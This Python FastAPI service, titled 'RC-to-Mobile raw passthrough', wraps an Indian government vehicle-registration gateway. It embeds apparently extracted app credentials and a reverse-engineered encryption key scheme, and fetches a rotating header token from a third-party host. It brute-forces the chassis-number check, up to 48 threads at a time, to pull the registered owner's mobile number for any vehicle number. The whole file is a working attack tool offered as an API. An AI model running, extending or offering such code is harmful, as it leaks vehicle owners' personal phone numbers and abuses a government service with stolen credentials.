from __future__ import annotations
from fastapi import FastAPI, Query
from fastapi.responses import JSONResponse, Response
from pydantic import BaseModel
import base64, json, re, threading, time, urllib3, asyncio
from concurrent.futures import ThreadPoolExecutor, as_completed, TimeoutError

import requests
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad

urllib3.disable_warnings()

NAPIX_CLIENT_ID = "b91c303443f61b37106750823881cd2f"
NAPIX_CLIENT_SECRET = "de83eeeb148878ae375f28756492e8a0"
NAPIX_PARAM1 = "0FLeCByHcg3b3VNw"
NAPIX_PARAM2 = "2.0.145"
PARAM1_URL = "https://ajsjajsjdjsusuxjz-zephrex.vercel.app/token?tkn=generate"
RC_TIMEOUT = 38.0

SECRET_PADDING = '!~)#@*&^'
GATEWAY_BASE_URL = 'https://delhigw.napix.gov.in/nic/parivahan'
UPDATE_MOBILE_URL = GATEWAY_BASE_URL + '/mparivahan/wrapperapi/vahan/vahancapi/updatemobile/getMobileNo'
HYPOTHECATION_SEARCH_URL = GATEWAY_BASE_URL + '/mparivahan/wrapperapi/vahan/vahancapi/hpt/search'
STATE_OFFICE_URL = GATEWAY_BASE_URL + '/mparivahan/wrapperapi/vahan/vahancapi/masterconfig/getstate_cdOffcd'
ANDROID_USER_AGENT = 'okhttp/4.9.2'
DIGITS = '0123456789'
ALPHABET_LETTERS = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ'

thread_lock = threading.Lock()
cached_token = None
token_timestamp = 0.0
global_session = None
global_executor = None
SEMAPHORE = threading.Semaphore(48)
TOKEN_TIME_TO_LIVE = 280


def key_generator(token_timestamp_value):
    t = str(token_timestamp_value)
    return (t[-4:][::-1] + t[:4][::-1] + SECRET_PADDING).encode()


def encrypt_payload(payload_obj, token_timestamp_value):
    plaintext = json.dumps(payload_obj, separators=(',', ':'))
    cipher = AES.new(key_generator(token_timestamp_value), AES.MODE_ECB)
    encrypted = cipher.encrypt(pad(plaintext.encode(), 16))
    return base64.b64encode(base64.b64encode(encrypted).decode().encode()).decode()


def decrypt_payload(encrypted_b64, token_timestamp_value):
    outer_decoded = base64.b64decode(encrypted_b64).decode()
    inner_decoded = base64.b64decode(outer_decoded)
    cipher = AES.new(key_generator(token_timestamp_value), AES.MODE_ECB)
    plaintext = unpad(cipher.decrypt(inner_decoded), 16)
    return json.loads(plaintext.decode())


def normalize_rc(rc_value):
    return re.sub(r'[\s\-]', '', rc_value.upper())
# Sbl2nsi2

def office_code_string(value):
    if value is None or value == '':
        return None
    try:
        return str(int(value))
    except Exception:
        return str(value)


def session_singleton():
    global global_session
    if global_session is None:
        with thread_lock:
            if global_session is None:
                sess = requests.Session()
                sess.verify = False
                sess.headers['User-Agent'] = ANDROID_USER_AGENT
                adapter = requests.adapters.HTTPAdapter(pool_connections=64, pool_maxsize=64, max_retries=0)
                sess.mount('https://', adapter)
                sess.mount('http://', adapter)
                global_session = sess
    return global_session


def global_executor_init(workers=48):
    global global_executor
    if global_executor is None:
        global_executor = ThreadPoolExecutor(max_workers=workers)
    return global_executor


def refresh_param1():
    global NAPIX_PARAM1
    try:
        r = session_singleton().get(PARAM1_URL, timeout=15)
        j = r.json()
        if j.get('status') == 'success' and j.get('token'):
            with thread_lock:
                NAPIX_PARAM1 = str(j['token'])
            return NAPIX_PARAM1
    except Exception:
        pass
    return None


def token_fetch(force_refresh=0):
    global cached_token, token_timestamp
    with thread_lock:
        if not force_refresh and cached_token and time.time() - token_timestamp < TOKEN_TIME_TO_LIVE:
            return cached_token
        for attempt in range(3):
            try:
                response = session_singleton().post(
                    GATEWAY_BASE_URL + '/oauth2/token',
                    data={
                        'grant_type': 'client_credentials',
                        'scope': 'napix',
                        'client_id': NAPIX_CLIENT_ID,
                        'client_secret': NAPIX_CLIENT_SECRET
                    },
                    headers={
                        'Content-Type': 'application/x-www-form-urlencoded',
                        'User-Agent': ANDROID_USER_AGENT
                    },
                    timeout=(8, 15)
                )
                if response.status_code == 200:
                    token_value = response.json().get('access_token')
                    if token_value:
                        cached_token, token_timestamp = token_value, time.time()
                        return token_value
            except Exception:
                time.sleep(.3 * (attempt + 1))
        return cached_token if cached_token and time.time() - token_timestamp < 900 else None


def post_api_call(url, token_value, payload_obj, max_retries=3):
    last_response = None
    last_data = None
    last_status = None
    for outer_attempt in range(max_retries + 1):
        timestamp_ms = str(int(time.time() * 1000))
        headers = {
            'Authorization': 'Bearer ' + token_value,
            'timestamp': timestamp_ms,
            'Param1': NAPIX_PARAM1,
            'Param2': NAPIX_PARAM2,
            'Content-Type': 'application/json; charset=utf-8',
            'Accept': 'application/json',
            'User-Agent': ANDROID_USER_AGENT
        }
        response = None
        for attempt in range(4):
            try:
                with SEMAPHORE:
                    response = session_singleton().post(
                        url, headers=headers,
                        data=json.dumps({'data': encrypt_payload(payload_obj, timestamp_ms)}),
                        timeout=(10, 25)
                    )
                break
            except Exception:
                time.sleep(.12 * (attempt + 1))
        if response is None:
            return None, timestamp_ms, last_data, last_status

        if response.status_code in (401, 403):
            refreshed = token_fetch(force_refresh=1)
            if refreshed and outer_attempt < max_retries:
                token_value = refreshed
                time.sleep(0.2 * (outer_attempt + 1))
                continue
            return response, timestamp_ms, last_data, last_status

        if response.status_code != 200:
            last_status = response.status_code
            if outer_attempt < max_retries:
                time.sleep(0.2 * (outer_attempt + 1))
                continue
            return response, timestamp_ms, last_data, last_status

        try:
            data_obj = decrypt_payload(response.json()['data'], timestamp_ms)
        except Exception:
            if outer_attempt < max_retries:
                time.sleep(0.2 * (outer_attempt + 1))
                continue
            return response, timestamp_ms, last_data, last_status

        last_data = data_obj
        last_status = 200

        if is_param1_error(data_obj):
            if refresh_param1() and outer_attempt < max_retries:
                time.sleep(0.2 * (outer_attempt + 1))
                continue
            return response, timestamp_ms, last_data, last_status

        if is_token_error(data_obj):
            refreshed = token_fetch(force_refresh=1)
            if refreshed and outer_attempt < max_retries:
                token_value = refreshed
                time.sleep(0.2 * (outer_attempt + 1))
                continue
            return response, timestamp_ms, last_data, last_status

        return response, timestamp_ms, last_data, last_status
    return last_response, str(int(time.time() * 1000)), last_data, last_status


def is_param1_error(data_obj) -> bool:
    try:
        if isinstance(data_obj, dict):
            for key in ('statusCode', 'status_code', 'status', 'code'):
                if str(data_obj.get(key) or '') in ('WRPR076', 'WRPR098', 'CTZN076', 'CTZN098'):
                    return True
            description = str(data_obj.get('statusDesc') or data_obj.get('message') or '')
            dl = description.lower()
            if 'token has been expired' in dl or 'logout and login' in dl or 'user token' in dl:
                return True
            api_message = data_obj.get('apiMessage')
            if isinstance(api_message, dict) and str(api_message.get('statusCode') or '') in (
                'WRPR076', 'WRPR098', 'CTZN076', 'CTZN098'
            ):
                return True
    except Exception:
        pass
    return False


def is_token_error(data_obj) -> bool:
    try:
        if isinstance(data_obj, dict):
            for key in ('statusCode', 'status_code', 'status', 'code'):
                if str(data_obj.get(key) or '') in ('WRPR077', 'WRPR078'):
                    return True
            description = str(data_obj.get('statusDesc') or data_obj.get('message') or '')
            if 'invalid token' in description.lower() and 'user token' not in description.lower():
                return True
    except Exception:
        pass
    return False


def fetch_state_and_office(rc_value, token_value):
    response, timestamp_ms, data_obj, status_code = post_api_call(
        STATE_OFFICE_URL, token_value,
        {'regNo': rc_value},
        max_retries=2
    )
    if response is not None and response.status_code == 200 and isinstance(data_obj, dict):
        if is_param1_error(data_obj):
            return None, None
        state_cd = data_obj.get('stateCd')
        off_cd = office_code_string(data_obj.get('offCd'))
        if state_cd and off_cd:
            return state_cd, off_cd
    return None, None


def try_one_combination(rc_value, office_code, chassis_char, token_value, state_code):
    response, timestamp_ms, data_obj, status_code = post_api_call(
        UPDATE_MOBILE_URL, token_value,
        {'regnNo': rc_value, 'stateCode': state_code, 'chassisNo': str(chassis_char), 'officeCode': str(office_code)},
        max_retries=3
    )
    if response is None:
        return None, 0, 0, None
    if response.status_code == 401:
        return None, 0, 1, None
    if response.status_code != 200:
        return data_obj, 0, 0, status_code
    if data_obj is None:
        return None, 0, 0, status_code
    if is_param1_error(data_obj):
        return None, 0, 1, None
    if is_token_error(data_obj):
        return None, 0, 1, None
    inner_data = data_obj.get('data') if isinstance(data_obj, dict) else None
    success = isinstance(inner_data, dict) and inner_data.get('mobileNo') not in (None, '')
    return data_obj, int(success), 0, status_code


def fast_brute_force_search(rc_value, chassis_hint=None, full=0, _stat=None):
    rc_value = normalize_rc(rc_value)
    if not rc_value:
        return None, None, None

    token_value = token_fetch()
    if not token_value:
        return None, None, None

    if _stat is None:
        _stat = {}
    _stat['tried'] = 0
    _stat['tokerr'] = 0
    stat_lock = threading.Lock()

    chassis_char = None
    if chassis_hint:
        chassis_char = normalize_rc(str(chassis_hint))[-1:]
        if chassis_char not in (DIGITS + ALPHABET_LETTERS):
            chassis_char = None

    state_code, office_code_from_master = fetch_state_and_office(rc_value, token_value)
    if not state_code or not office_code_from_master:
        if refresh_param1():
            state_code, office_code_from_master = fetch_state_and_office(rc_value, token_value)
        if not state_code or not office_code_from_master:
            return None, None, None

    stop_event = threading.Event()
    found_box = []
    last_data_box = []
    last_status_box = []
    tried_set = set()

    def one_task(office_code, chassis_char_to_try):
        if stop_event.is_set():
            return
        data_obj, success, auth_failed, status_code = try_one_combination(rc_value, office_code, chassis_char_to_try, token_value, state_code)
        with stat_lock:
            _stat['tried'] += 1
            if auth_failed:
                _stat['tokerr'] += 1
            if data_obj is not None:
                last_data_box.append(data_obj)
                last_status_box.append(status_code)
        if auth_failed:
            refresh_param1()
            refreshed_token = token_fetch(1)
            tok = refreshed_token or token_value
            data_obj, success, _, status_code = try_one_combination(rc_value, office_code, chassis_char_to_try, tok, state_code)
            if data_obj is not None:
                with stat_lock:
                    last_data_box.append(data_obj)
                    last_status_box.append(status_code)
        if success and data_obj:
            found_box.append(data_obj)
            stop_event.set()

    def batch_run(office_codes_list, chassis_chars=DIGITS):
        if chassis_char:
            chassis_chars = [chassis_char]
        futures = []
        for office_code in office_codes_list:
            office_code = office_code_string(office_code)
            if not office_code:
                continue
            for chassis_char_to_try in chassis_chars:
                key = office_code + ':' + chassis_char_to_try
                if key in tried_set:
                    continue
                tried_set.add(key)
                futures.append(global_executor_init().submit(one_task, office_code, chassis_char_to_try))
        if not futures:
            return 0
        for future in as_completed(futures):
            if found_box:
                stop_event.set()
                for fut in futures:
                    fut.cancel()
                return 1
        return int(bool(found_box))

    if batch_run([office_code_from_master]):
        return found_box[0], found_box[0], 200

    if batch_run([office_code_from_master], ALPHABET_LETTERS):
        return found_box[0], found_box[0], 200

    if found_box:
        return found_box[0], found_box[0], 200
    if last_data_box:
        return None, last_data_box[-1], last_status_box[-1] if last_status_box else None
    return None, None, None


def rc_raw(rc_value: str, chassis: str | None = None, full: int = 0, timeout: float = 38.0):
    rc_normalized = normalize_rc(rc_value or '')
    if not rc_normalized:
        return None
    with ThreadPoolExecutor(max_workers=1) as executor:
        stat = {}
        try:
            found, last, status = executor.submit(fast_brute_force_search, rc_normalized, chassis, full, stat).result(timeout=timeout)
        except TimeoutError:
            return None
        except Exception:
            return None
    if found is not None:
        return found
    return last


app = FastAPI(title="RC-to-Mobile raw passthrough")


class RcReq(BaseModel):
    vehicle_number: str
    chassis: str | None = None
    full: int = 0


@app.get('/health')
def health():
    return {'ok': True}


@app.get('/api/v1/vehicle')
async def rc_get(number: str = Query(...), chassis: str | None = Query(default=None), full: int = Query(default=0)):
    data = await asyncio.to_thread(rc_raw, number, chassis, 1 if full else 0, RC_TIMEOUT)
    if data is None:
        return Response(content='null', media_type='application/json')
    return JSONResponse(content=data)


@app.post('/api/v1/vehicle')
async def rc_post(body: RcReq):
    data = await asyncio.to_thread(rc_raw, body.vehicle_number, body.chassis, 1 if body.full else 0, RC_TIMEOUT)
    if data is None:
        return Response(content='null', media_type='application/json')
    return JSONResponse(content=data)


session_singleton()
global_executor_init(48)
token_fetch()
refresh_param1()

handler = app
#shwnsnwj
if __name__ == "__main__":
    import uvicorn
    uvicorn.run(app, host="0.0.0.0", port=8000)
